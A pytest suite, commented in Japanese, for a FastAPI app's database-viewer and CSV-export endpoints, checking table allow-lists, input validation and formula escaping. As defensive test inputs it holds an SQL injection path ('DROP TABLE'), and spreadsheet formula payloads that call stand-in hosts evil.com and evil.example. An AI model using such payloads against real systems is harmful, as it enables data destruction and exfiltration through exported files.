"""DB ビューア系エンドポイント（routers/market.py）の最小テスト。

`{table}` がクエリに渡る経路（schema/preview/stats/export）を最優先で押さえ、
許可外テーブル名で 404 を返すこと（情報漏えい・SQLi 回帰の検出）を検証する。
正常系は conftest の TestClient / fixture DB・ファクトリを再利用して 200＋期待スキーマを確認。
"""
import os
import sys
from datetime import date, datetime

import pytest
from fastapi.testclient import TestClient
from sqlalchemy import text

os.environ.setdefault("APP_SECRET_KEY", "test-secret-key")
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

import api  # noqa: E402
import database  # noqa: E402
from routers import market  # noqa: E402
from routers.market import _csv_safe  # noqa: E402

client = TestClient(api.app)


@pytest.fixture(autouse=True)
def _override_db(db):
    """conftest の in-memory Session を api.get_db に注入し、後始末で override をクリア。"""
    api.app.dependency_overrides[api.get_db] = lambda: db
    yield
    api.app.dependency_overrides.clear()


# ── /api/db/tables ──────────────────────────────────────────────────────────

class TestDbTables:
    def test_returns_table_list(self):
        r = client.get("/api/db/tables")
        assert r.status_code == 200
        body = r.json()
        names = {t["name"] for t in body["tables"]}
        assert {"companies", "financial_records", "macro_data"} <= names
        for t in body["tables"]:
            assert {"name", "row_count", "column_count"} <= t.keys()


# ── /api/db/schema/{table} ──────────────────────────────────────────────────

class TestDbSchema:
    def test_valid_table_returns_columns(self, db, make_company):
        db.add(make_company()); db.commit()
        r = client.get("/api/db/schema/companies")
        assert r.status_code == 200
        body = r.json()
        assert body["table"] == "companies"
        assert any(c["name"] == "edinet_code" for c in body["columns"])

    def test_unknown_table_returns_404(self):
        r = client.get("/api/db/schema/secret_table")
        assert r.status_code == 404

    def test_sql_injection_attempt_returns_404(self):
        r = client.get("/api/db/schema/companies;DROP TABLE companies")
        assert r.status_code == 404


# ── /api/db/preview/{table} ─────────────────────────────────────────────────

class TestDbPreview:
    def test_valid_table_returns_rows(self, db, make_company):
        db.add(make_company()); db.commit()
        r = client.get("/api/db/preview/companies")
        assert r.status_code == 200
        body = r.json()
        assert body["total"] == 1
        assert body["rows"][0]["edinet_code"] == "E00001"

    def test_unknown_table_returns_404(self):
        assert client.get("/api/db/preview/users").status_code == 404

    def test_invalid_limit_returns_400(self):
        assert client.get("/api/db/preview/companies?limit=0").status_code == 400

    def test_invalid_order_returns_400(self):
        assert client.get("/api/db/preview/companies?order=sideways").status_code == 400

    def test_invalid_sort_column_returns_400(self):
        assert client.get("/api/db/preview/companies?sort=nonexistent").status_code == 400

    def test_numeric_col_with_non_numeric_filter_returns_400(self):
        r = client.get("/api/db/preview/financial_records?filter_col=year&filter_val=abc")
        assert r.status_code == 400

    def test_numeric_col_with_valid_filter_returns_200(self, db, make_fin):
        db.add(make_fin(year=2023)); db.commit()
        r = client.get("/api/db/preview/financial_records?filter_col=year&filter_val=2023")
        assert r.status_code == 200


# ── /api/db/stats/{table} ───────────────────────────────────────────────────

class TestDbStats:
    def test_valid_table_returns_stats(self, db, make_fin):
        db.add(make_fin(pl_revenue=1000.0)); db.commit()
        r = client.get("/api/db/stats/financial_records")
        assert r.status_code == 200
        body = r.json()
        assert body["row_count"] == 1
        assert any(s["name"] == "pl_revenue" for s in body["stats"])

    def test_empty_table_returns_200(self):
        r = client.get("/api/db/stats/macro_data")
        assert r.status_code == 200
        assert r.json()["row_count"] == 0

    def test_unknown_table_returns_404(self):
        assert client.get("/api/db/stats/__proc").status_code == 404


# ── /api/db/relations ───────────────────────────────────────────────────────

class TestDbRelations:
    def test_returns_tables_and_relations(self):
        r = client.get("/api/db/relations")
        assert r.status_code == 200
        body = r.json()
        assert body["tables"] and body["relations"]
        rel = body["relations"][0]
        assert {"from_table", "from_column", "to_table", "to_column"} <= rel.keys()


# ── /api/db/company/{edinet_code} ───────────────────────────────────────────

class TestDbCompanyDrilldown:
    def test_valid_company_returns_records(self, db, make_company, make_fin):
        db.add(make_company()); db.add(make_fin(year=2023)); db.commit()
        r = client.get("/api/db/company/E00001")
        assert r.status_code == 200
        body = r.json()
        assert body["company"]["edinet_code"] == "E00001"
        assert len(body["financial_records"]) == 1

    def test_malformed_code_returns_400(self):
        assert client.get("/api/db/company/BAD").status_code == 400

    def test_unknown_code_returns_404(self):
        assert client.get("/api/db/company/E99999").status_code == 404


# ── _csv_safe ────────────────────────────────────────────────────────────────

class TestCsvSafe:
    @pytest.mark.parametrize("raw,expected", [
        ("=SUM(A1)", "'=SUM(A1)"),
        ("+1234",   "'+1234"),
        ("-1",      "'-1"),
        ("@foo",    "'@foo"),
        ("\t注入",  "'\t注入"),
        ("\r注入",  "'\r注入"),
        ("普通のテキスト", "普通のテキスト"),
        ("",        ""),
        (42,        42),
        (3.14,      3.14),
        (None,      None),
    ])
    def test_sanitizes_dangerous_prefix(self, raw, expected):
        assert _csv_safe(raw) == expected


# ── /api/db/export/{table} ──────────────────────────────────────────────────

class TestDbExport:
    def test_valid_table_returns_csv(self, db, make_company):
        db.add(make_company()); db.commit()
        r = client.get("/api/db/export/companies")
        assert r.status_code == 200
        assert "edinet_code" in r.text
        assert "E00001" in r.text

    def test_formula_prefix_is_escaped(self, db, make_company):
        db.add(make_company(name="=HYPERLINK(\"evil.com\",\"click\")")); db.commit()
        r = client.get("/api/db/export/companies")
        assert r.status_code == 200
        assert "'=HYPERLINK" in r.text

    def test_unknown_table_returns_404(self):
        assert client.get("/api/db/export/pg_user").status_code == 404

    def test_invalid_limit_zero_returns_400(self):
        assert client.get("/api/db/export/companies?limit=0").status_code == 400

    def test_invalid_limit_over_max_returns_400(self):
        assert client.get("/api/db/export/companies?limit=10001").status_code == 400

    def test_numeric_col_with_non_numeric_filter_returns_400(self):
        r = client.get("/api/db/export/financial_records?filter_col=year&filter_val=abc")
        assert r.status_code == 400


# ── /api/export/csv ─────────────────────────────────────────────────────────

class TestExportCsv:
    def test_returns_csv_with_header(self, db, make_metric):
        db.add(make_metric(pl_revenue=1000.0)); db.commit()
        r = client.get("/api/export/csv")
        assert r.status_code == 200
        assert "証券コード" in r.text

    def test_company_name_formula_is_escaped(self, db, make_metric):
        db.add(make_metric(company_name="=IMPORTDATA(\"http://evil.example\")")); db.commit()
        r = client.get("/api/export/csv")
        assert r.status_code == 200
        assert "'=IMPORTDATA" in r.text

    def test_header_and_values_stay_aligned(self, db, make_metric):
        """見出しと値が同じ定義（CSV_COLUMNS）から出ること（#489）。

        見出しの列と値の列を別々に並べていた頃は、片方だけ足すと値が1つ隣へずれる
        （**エラーにならない**）。1つの対から両方を導く形に変えたので、ここでは
        「列数が一致する」ことと「代表的な値が正しい位置に出る」ことを縛る。
        """
        from routers.market import CSV_COLUMNS, CSV_FIELDS, CSV_HEADER

        db.add(make_metric(pl_revenue=1234.0, per=9.5)); db.commit()
        r = client.get("/api/export/csv")
        assert r.status_code == 200
        lines = [ln for ln in r.text.splitlines() if ln.strip()]
        head, first = lines[0].split(","), lines[1].split(",")
        assert head == list(CSV_HEADER)
        assert len(first) == len(CSV_HEADER) == len(CSV_FIELDS) == len(CSV_COLUMNS)
        assert first[CSV_FIELDS.index("pl_revenue")] == "1234.0"
        assert first[CSV_FIELDS.index("per")] == "9.5"

    def test_year_filter_still_applies_after_column_scoping(self, db, make_metric):
        """列指定クエリへ変えたときに filter_by が使えなくなる（#489）。

        `db.query(*cols)` は `filter_by` のエンティティを持たないため、明示条件へ
        書き換えた。年で絞れなくなっても CSV は返るので**気づけない**種類の回帰。
        """
        db.add(make_metric(year=2023, pl_revenue=111.0))
        db.add(make_metric(edinet_code="E00002", sec_code="0002", year=2024,
                           pl_revenue=222.0))
        db.commit()
        body = client.get("/api/export/csv?year=2024").text
        assert "222.0" in body and "111.0" not in body


# ── 登録表と表示漏れ（2026-12-01 の監査）─────────────────────────────────────
# 手書きの許可リストが表の追加に追従せず、ORM の 28 表のうち 6 表しか画面に出ていなかった。
# 表を足しても失敗として現れないので、ORM の全表と登録表をここで照合する。

class TestViewerRegistry:
    def test_every_orm_table_is_shown_or_excluded(self):
        orm = set(database.Base.metadata.tables)
        shown = set(market._DB_VIEWER_TABLES)
        excluded = set(market._DB_VIEWER_EXCLUDED)
        assert not shown & excluded, f"表示と除外の両方に載っている: {sorted(shown & excluded)}"
        missing = orm - shown - excluded
        assert not missing, (
            f"DB ビューアの登録表に無い ORM の表: {sorted(missing)}。routers/market.py の "
            "_DB_VIEWER_GROUPS（画面に出す）か _DB_VIEWER_EXCLUDED（`exempt:` 理由付きで出さない）へ1行足す"
        )
        assert not (shown | excluded) - orm, f"ORM に無い表が登録されている: {sorted((shown | excluded) - orm)}"

    def test_exclusions_state_a_reason(self):
        for name, reason in market._DB_VIEWER_EXCLUDED.items():
            assert reason.startswith("exempt:"), name
            assert reason[len("exempt:"):].strip(), f"{name}: 除外の理由が空"

    def test_registry_keys_are_the_table_names(self):
        for name, model in market._DB_VIEWER_TABLES.items():
            assert model.__tablename__ == name

    def test_views_are_not_shown(self):
        # VIEW は出さない（2026-12-01 のユーザー決定・統計タブの全列集計を毎回 VIEW で計算させない）
        assert not set(market._DB_VIEWER_TABLES) & set(database.ViewBase.metadata.tables)


class TestExcludedTablesAreNotServed:
    @pytest.mark.parametrize("path", ["schema", "preview", "stats", "export"])
    @pytest.mark.parametrize("table", sorted(market._DB_VIEWER_EXCLUDED))
    def test_returns_404(self, table, path):
        assert client.get(f"/api/db/{path}/{table}").status_code == 404

    def test_not_listed(self):
        names = {t["name"] for t in client.get("/api/db/tables").json()["tables"]}
        assert not names & set(market._DB_VIEWER_EXCLUDED)


class TestTablesListing:
    def _by_name(self):
        return {t["name"]: t for t in client.get("/api/db/tables").json()["tables"]}

    def test_every_registered_table_is_listed_with_its_group(self):
        tables = client.get("/api/db/tables").json()["tables"]
        assert [t["name"] for t in tables] == list(market._DB_VIEWER_TABLES)
        for t in tables:
            assert t["group"] == market._DB_VIEWER_GROUP_OF[t["name"]]

    def test_price_table_freshness_is_latest_trade_date(self, db, make_company, make_price):
        db.add(make_company())
        db.add(make_price(trade_date="2023-01-04"))
        db.add(make_price(trade_date="2023-01-05"))
        db.commit()
        item = self._by_name()["stock_price_daily"]
        assert item["row_count"] == 2
        assert item["last_updated_col"] == "trade_date"
        assert item["last_updated"] == "2023-01-05"

    def test_analysis_table_freshness_is_computed_at(self, db):
        # 以前は updated_at / created_at しか見ず、computed_at だけを持つ表は「—」になっていた
        db.add(database.RegressionResult(edinet_code="E00001", year=2023, period_end=date(2023, 3, 31),
                                         computed_at=datetime(2026, 11, 30, 9, 0)))
        db.commit()
        item = self._by_name()["regression_results"]
        assert item["last_updated_col"] == "computed_at"
        assert item["last_updated"] == "2026-11-30 18:00:00 JST"   # UTC 保存 → JST 表示

    def test_every_registered_table_has_a_freshness_column(self):
        lacking = [n for n, m in market._DB_VIEWER_TABLES.items() if market._freshness_column(m) is None]
        assert not lacking, f"「最終更新」に使える列が無い表（_FRESHNESS_COLUMNS に列名を足す）: {lacking}"


class TestRelationsFromForeignKeys:
    def test_relations_are_the_fk_definitions(self):
        rels = client.get("/api/db/relations").json()["relations"]
        pairs = {(r["from_table"], r["from_column"], r["to_table"]) for r in rels}
        expected = {
            (name, col.name, fk.column.table.name)
            for name, model in market._DB_VIEWER_TABLES.items()
            for col in model.__table__.columns
            for fk in col.foreign_keys
        }
        assert pairs == expected
        # 手書きの一覧だった頃に落としていた、実在する FK
        assert ("statement_disclosure", "edinet_code", "companies") in pairs


class TestRelationsForTheDiagram:
    """ER 図の材料（論理参照・VIEW・実 DB との照合）。正本は schema_relations.py。"""

    def _body(self):
        r = client.get("/api/db/relations")
        assert r.status_code == 200
        return r.json()

    def test_logical_relations_are_served(self):
        body = self._body()
        pairs = {(r["from_table"], r["to_table"], r["kind"]) for r in body["logical_relations"]}
        assert ("regression_results", "financial_records", "ref") in pairs
        assert ("macro_beta_loadings", "macro_beta_meta", "ref") in pairs
        assert ("ttm_financial_records", "financial_records", "derived") in pairs
        for r in body["relations"] + body["logical_relations"]:
            assert r["card_from"] in ("1", "0..1", "0..N", "1..N")
            assert r["card_to"] in ("1", "0..1", "0..N", "1..N")

    def test_excluded_tables_are_not_drawn(self):
        body = self._body()
        names = {t["name"] for t in body["tables"]}
        ends = ({r["from_table"] for r in body["logical_relations"]}
                | {r["to_table"] for r in body["logical_relations"]})
        assert not (names | ends) & set(market._DB_VIEWER_EXCLUDED)

    def test_views_are_drawn_but_not_listed(self):
        body = self._body()
        views = {t["name"] for t in body["tables"] if t["kind"] == "view"}
        assert views == set(database.ViewBase.metadata.tables)
        assert {v["view"] for v in body["view_sources"]} == views
        # 表の一覧（詳細を開ける表）には出さない（2026-12-01 の決定）
        listed = {t["name"] for t in client.get("/api/db/tables").json()["tables"]}
        assert not views & listed

    def test_tables_carry_group_and_key_columns(self):
        by_name = {t["name"]: t for t in self._body()["tables"]}
        fr = by_name["financial_records"]
        assert fr["group"] == market._DB_VIEWER_GROUP_OF["financial_records"]
        cols = {c["name"]: c for c in fr["columns_detail"]}
        assert cols["edinet_code"]["fk"] == "companies.edinet_code" and cols["edinet_code"]["key"]
        assert cols["doc_id"]["ref"] and cols["doc_id"]["key"]          # xbrl_raw_documents を指す
        assert not cols["pl_revenue"]["key"]                             # 既定では箱に出さない
        assert ["edinet_code", "period_end", "period_type", "year"] in fr["composite_unique"]
        companies = {c["name"]: c for c in by_name["companies"]["columns_detail"]}
        assert companies["edinet_code"]["uk"]

    def test_catalog_reports_tables_outside_the_orm(self, db):
        db.execute(text("CREATE TABLE legacy_only_in_db (x INTEGER)"))
        try:
            catalog = self._body()["catalog"]
            assert "legacy_only_in_db" in catalog["db_only"]
            assert catalog["missing"] == []
        finally:
            db.execute(text("DROP TABLE legacy_only_in_db"))


class TestDrilldownCrossTable:
    def test_counts_every_shown_table_with_edinet_code(self, db, make_company, make_fin):
        db.add(make_company())
        db.add(make_fin(year=2023))
        db.add(make_fin(year=2024, period_end=date(2024, 3, 31)))
        db.add(make_fin(edinet_code="E00002", year=2023))   # 別の社は数えない
        db.add(database.RegressionResult(edinet_code="E00001", year=2023, period_end=date(2023, 3, 31)))
        db.commit()
        body = client.get("/api/db/company/E00001").json()
        counts = {c["table"]: c["count"] for c in body["table_counts"]}
        expected = {n for n, m in market._DB_VIEWER_TABLES.items()
                    if "edinet_code" in m.__table__.columns and n != "companies"}
        assert set(counts) == expected
        assert counts["financial_records"] == 2
        assert counts["regression_results"] == 1
        assert counts["statement_disclosure"] == 0
        assert not set(counts) & set(market._DB_VIEWER_EXCLUDED)
        for c in body["table_counts"]:
            assert c["group"] == market._DB_VIEWER_GROUP_OF[c["table"]]

    def test_financial_columns_exist_in_financial_records(self):
        # 画面に VIEW にしか無い roe を直書きしていて、常に NULL を出していた
        cols = set(database.FinancialRecord.__table__.columns.keys())
        missing = [c for c in market._DRILLDOWN_FIN_COLUMNS if c not in cols]
        assert not missing, f"financial_records に無い列を表示しようとしている（常に NULL になる）: {missing}"
        assert "period_type" in market._DRILLDOWN_FIN_COLUMNS   # 通期と半期を見分ける

    def test_response_carries_the_column_list(self, db, make_company, make_fin):
        db.add(make_company())
        db.add(make_fin(year=2023))
        db.commit()
        body = client.get("/api/db/company/E00001").json()
        assert body["financial_columns"] == list(market._DRILLDOWN_FIN_COLUMNS)
        assert body["financial_records"][0]["period_type"] == "annual"
        assert "is_active" in body["company"]   # 企業の項目は全列を返す（画面も全列を描く）


class TestExportOrder:
    def test_export_follows_the_preview_default_order(self, db, make_company):
        # 並び無しで上限で切ると、どの行が入るかが DB の返却順で決まる
        db.add(make_company(edinet_code="E00001", sec_code="1001"))
        db.add(make_company(edinet_code="E00002", sec_code="1002"))
        db.commit()
        lines = client.get("/api/db/export/companies").text.splitlines()
        assert "E00002" in lines[1] and "E00001" in lines[2]   # 主キー（id）の降順
